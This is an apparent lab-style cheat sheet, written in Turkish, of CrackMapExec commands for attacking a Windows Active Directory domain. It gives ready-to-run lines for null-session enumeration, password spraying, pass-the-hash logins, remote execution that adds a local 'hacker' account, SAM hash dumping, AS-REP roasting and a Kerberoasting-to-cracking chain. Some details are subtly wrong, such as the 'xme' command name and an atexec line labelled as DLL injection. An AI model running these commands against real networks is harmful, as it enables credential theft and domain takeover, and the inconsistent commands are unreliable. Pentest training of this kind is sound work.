# CME Söz Dizimi

```
crackmapexec smb TARGET -u USER -p PASS/HASH [OPTIONS]
```

# AĞ KEŞFİ

```
xme smb 172.16.5.0/24          # Anonim tarama
xme smb 172.16.5.0/24 -u '' -p ''  # Açık boş oturum (null session)

# Port ve Servis Taraması
xme smb 172.16.5.0/24 --gen-relay-list relay_targets.txt
xme winrm 172.16.5.0/24
xme ldap 172.16.5.0/24
```

# KİMLİK BİLGİSİ DOĞRULAMA

```
xme smb 172.16.5.130 -u backupagent -p Summer18!
xme smb 172.16.5.0/24 -u administrator -p Password123
xme smb 172.16.5.0/24 -u users.txt -p 'Summer18!' --continue-on-success
xme smb 172.16.5.130 -u BACKUPAGENT -H aabbccddeeff00112233445566778899 --local-auth
```

# DOMAIN KEŞFİ

```
# Domain Kullanıcı Tespiti
xme smb 172.16.5.130 -u '' -p '' --users
xme ldap 172.16.5.130 -u administrator -p pass --kdcHost dc01.inlanefreight.local

# Grup Üyelikleri
xme smb dc01.inlanefreight.local --groups -u admin -p pass
xme smb dc01 --sam  # Yerel SAM kullanıcıları

# Paylaşımlar ve İzinler
xme smb 172.16.5.130 -u backupagent -p hash --shares
xme smb 172.16.5.130 --share-access -u admin -p pass
```

# YATAY HAREKET

```
xme smb 172.16.5.0/24 -u admin -p pass -x "whoami /all"
xme winrm target -u admin -p pass
xme winrm 172.16.5.130 -u admin -p pass -x "net user hacker P@ssw0rd /add"

# DLL Enjeksiyonu (Gizli)
xme smb target -u admin -p pass --exec-method atexec -x "powershell.exe"
```

# YETKİ YÜKSELTME KONTROLLERİ

```
# Yerel Yönetici (Local Admin) Kontrolü
xme smb 172.16.5.0/24 --local-auth -u backupagent -H hash

# Kerberoast Yapılabilir Kullanıcılar
xme ldap dc01 -u admin -p pass --kerberos --kdcHost dc01.inlanefreight.local

# AS-REP Roasting
xme ldap dc01 -u '' -p '' --asreproast output.asreproast
```

# SIZMA SONRASI (POST-EXPLOITATION)

```
xme smb target -u admin -p pass --sam  # SAM dökümü
xme smb target --local-auth -u user -H hash --sam
xme smb dc01 -u admin -p pass --bloodhound
```

# Kerberoasting Zinciri

```
# SPN sahibi kullanıcıları bul
xme ldap dc01 -u admin -p pass --kerberos > spn_users.txt

# Bilet talep et (Roast)
GetUserSPNs.py -request -dc-ip dc01 inlanefreight/admin:pass

# Kırma ve PTH
hashcat -m 13100 roast_hashes.txt rockyou.txt
xme smb dc01 -u svc_account -H cracked_hash
```

# Önemli Parametreler

```
Parametre,Amaç,Örnek
--local-auth,Yerel hesaplar,PTH için zorunlu
--continue-on-success,Taramaya devam et,Parola püskürtme (Credential spraying)
--gen-relay-list,Relay hedefleri,Responder entegrasyonu
-d DOMAIN,Domain belirt,inlanefreight.local
--shares,Paylaşım keşfi,Yönetici kontrolü
--sam,Yerel SAM dökümü,Yetki kontrolü
```


